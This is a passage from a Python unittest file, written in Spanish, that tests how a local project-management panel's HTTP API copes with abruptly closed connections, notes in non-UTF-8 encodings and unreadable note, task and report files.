        conexion = socket.create_connection(("127.0.0.1", self.puerto), timeout=5)
        self.addCleanup(conexion.close)
        conexion.sendall(inicio.encode())
        return conexion

    def cabeceras(self, metodo, ruta, *mas):
        return "".join(
            f"{linea}\r\n"
            for linea in (f"{metodo} {ruta} HTTP/1.1", f"Host: 127.0.0.1:{self.puerto}", f"X-ManAgents-Token: {TOKEN}", *mas)
        )

    @staticmethod
    def cortar(conexion):
        """Cierra de golpe (RST), como un navegador que abandona la conexión."""
        conexion.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
        conexion.close()

    def sin_quejas(self):
        self.assertTrue(self.atendidas.acquire(timeout=5), "El servidor no terminó con la conexión")
        self.assertEqual(self.terminal.getvalue(), "")
        self.assertEqual(self.pedir("GET", "/api/proyectos")[0], 200)

    def test_si_la_pagina_se_va_antes_de_la_respuesta_no_se_queja(self):
        pedida, seguir = threading.Event(), threading.Event()
        proyectos = self.panel.proyectos

        def lento():
            pedida.set()
            seguir.wait(5)
            return proyectos()

        with mock.patch.object(self.panel, "proyectos", lento):
            conexion = self.conectar(self.cabeceras("GET", "/api/proyectos") + "\r\n")
            self.assertTrue(pedida.wait(5))
            self.cortar(conexion)
            seguir.set()
            self.sin_quejas()

    def test_si_la_pagina_se_va_a_mitad_del_cuerpo_no_se_queja(self):
        leyendo = threading.Event()
        cuerpo = servidor.Manejador._cuerpo

        def avisar(manejador):
            leyendo.set()
            return cuerpo(manejador)

        with mock.patch.object(servidor.Manejador, "_cuerpo", avisar):
            conexion = self.conectar(
                self.cabeceras("POST", "/api/tarea", "Content-Type: application/json", "Content-Length: 100")
                + '\r\n{"proyecto": "De'
            )
            self.assertTrue(leyendo.wait(5))
            self.cortar(conexion)
            self.sin_quejas()

    def test_si_la_pagina_se_va_a_mitad_de_la_peticion_no_se_queja(self):
        self.cortar(self.conectar("GET /api/proy"))
        self.sin_quejas()

    def test_un_fallo_de_verdad_sigue_saliendo_en_la_terminal(self):
        with mock.patch.object(self.panel, "proyectos", side_effect=RuntimeError("roto")):
            estado, datos = self.pedir("GET", "/api/proyectos")
        self.assertEqual(estado, 500)
        self.assertIn("terminal", datos["error"])
        self.assertIn("RuntimeError: roto", self.terminal.getvalue())

    def test_un_corte_dentro_del_panel_no_se_confunde_con_la_pagina(self):
        """Una tubería rota de una orden que lanza el panel es un fallo de ManAgents, no de la página."""
        with mock.patch.object(self.panel, "proyectos", side_effect=BrokenPipeError(32, "Broken pipe")):
            estado, _ = self.pedir("GET", "/api/proyectos")
        self.assertEqual(estado, 500)
        self.assertIn("BrokenPipeError", self.terminal.getvalue())


class NotasQueNoSeLeen(ConServidor):
    """Una nota en otra codificación se lee; la que no se puede leer se queda en su proyecto, y el panel dice por qué."""

    def setUp(self):
        super().setUp()
        self.otra = self.notas.parent / "Otra"
        self.otra.mkdir()
        (self.otra / "Ficha.md").write_text(FICHA.format(ruta=self.repo.parent / "Otra"), encoding="utf-8")

    def romper(self, nombre):
        (self.notas / nombre).unlink()
        (self.notas / nombre).mkdir()  # sirve también si las pruebas las pasa root, que lee lo que no tiene permiso
        return str(self.notas / nombre)

    def en_la_lista(self):
        estado, datos = self.pedir("GET", "/api/proyectos")
        self.assertEqual(estado, 200, datos)
        proyectos = {proyecto["nombre"]: proyecto for proyecto in datos["proyectos"]}
        self.assertEqual(set(proyectos), {"Demo", "Otra", "SinFicha"})
        return proyectos["Demo"]

    def detalle(self):
        estado, datos = self.pedir("GET", "/api/proyecto?nombre=Demo")
        self.assertEqual(estado, 200, datos)
        return datos

    def test_en_otra_codificacion_se_ve_igual_y_se_avisa_de_cual_es(self):
        antes = self.detalle()
        self.assertEqual(antes["aviso_sesiones"], [])
        for nombre in ("Ficha.md", "Tareas.md", "Bitacora.md"):
            with self.subTest(nombre):
                nota = self.notas / nombre
                crudo = nota.read_bytes()
                nota.write_bytes((crudo.decode() + "\nAñadido\n").encode())
                bien = self.detalle()
                nota.write_bytes((crudo.decode() + "\nAñadido\n").encode("cp1252"))
                self.assertTrue(self.en_la_lista()["tiene_ficha"])
                datos = self.detalle()
                (aviso,) = datos.pop("aviso_sesiones")
                self.assertIn(str(nota), aviso)
                self.assertIn("UTF-8", aviso)
                bien.pop("aviso_sesiones")
                self.assertEqual(datos, bien)
                nota.write_bytes(crudo)

    def test_las_reglas_en_otra_codificacion_tambien(self):
        reglas_md = self.configuracion.boveda / "Agente" / "Reglas.md"
        reglas_md.write_bytes("Sé breve.\n".encode("latin-1"))
        (aviso,) = self.detalle()["aviso_sesiones"]
        self.assertIn(str(reglas_md), aviso)

    def test_una_ficha_que_no_se_puede_leer_no_impide_arrancar_ni_ver_los_demas(self):
        ruta = self.romper("Ficha.md")
        self.panel.volcar_todo()  # lo primero que se hace al arrancar
        demo = self.en_la_lista()
        self.assertTrue(demo["tiene_ficha"])  # si no, ofrecería crear otra encima
        self.assertIn(ruta, demo["resumen"])
        datos = self.detalle()
        self.assertEqual(len(datos["aviso_sesiones"]), 1)
        self.assertIn(ruta, datos["aviso_sesiones"][0])
        self.assertIsNone(datos["arranque"])

    def test_con_la_ficha_ilegible_no_se_hace_nada_porque_no_se_sabe_en_que_carpeta(self):
        ruta = self.romper("Ficha.md")
        for camino, cuerpo in (
            ("/api/sesion", {}), ("/api/ficha", {}), ("/api/baja", {"confirmacion": "Demo"}), ("/api/reglas", {}),
            ("/api/archivar", {}), ("/api/servicio", {"servicio": "infra", "accion": "arrancar"}),
        ):
            with self.subTest(camino):
                estado, datos = self.pedir("POST", camino, {"proyecto": "Demo", **cuerpo})
                self.assertEqual(estado, 409)
                self.assertIn(ruta, datos["error"])
        self.assertTrue(self.repo.is_dir())
        self.assertEqual((self.lanzamientos, self.abiertas.lista()), ([], []))

    def test_unas_tareas_que_no_se_pueden_leer_dejan_ver_lo_demas_y_no_pasan_por_ninguna(self):
        ruta = self.romper("Tareas.md")
        demo = self.en_la_lista()
        self.assertIn(ruta, demo["resumen"])
        datos = self.detalle()
        self.assertEqual(len(datos["aviso_sesiones"]), 1)
        self.assertIn(ruta, datos["aviso_sesiones"][0])
        self.assertTrue(datos["ficha"])
        self.assertTrue(datos["bitacora"])
        estado, datos = self.pedir("POST", "/api/archivar", {"proyecto": "Demo"})
        self.assertEqual(estado, 500)
        self.assertIn(ruta, datos["error"])  # el motivo, y no «Error interno»

    def test_un_informe_guardado_que_no_se_puede_leer_no_esconde_los_demas(self):
        carpeta = self.notas / "Informes"
        carpeta.mkdir()
        (carpeta / "2026-12-20-0905-auto-x.md").write_text("---\ntarea: X\n---\n", encoding="utf-8")
        nombres = [f"2026-12-2{dia}-0905-auto-roto.md" for dia in (2, 1)]
        for nombre in nombres:
            (carpeta / nombre).touch()
        primera, segunda = (self.romper(f"Informes/{nombre}") for nombre in nombres)
        datos = self.detalle()
        self.assertEqual([uno["fichero"] for uno in datos["informes"]], [*nombres, "2026-12-20-0905-auto-x.md"])
        self.assertIn(primera, datos["informes"][0]["ilegible"])
        self.assertIn(segunda, datos["informes"][1]["ilegible"])
        self.assertIsNone(datos["informes"][2]["ilegible"])
        (aviso,) = datos["aviso_sesiones"]  # uno solo por muchos que sean
        self.assertIn("2 de los informes guardados", aviso)
        estado, abierto = self.pedir("GET", f"/api/informe?nombre=Demo&fichero={nombres[0]}")
        self.assertEqual(estado, 500)
        self.assertIn(primera, abierto["error"])
        Path(segunda).rmdir()
        (aviso,) = self.detalle()["aviso_sesiones"]
        self.assertEqual(aviso, datos["informes"][0]["ilegible"])  # si es uno, cuál y por qué


if __name__ == "__main__":
    unittest.main()
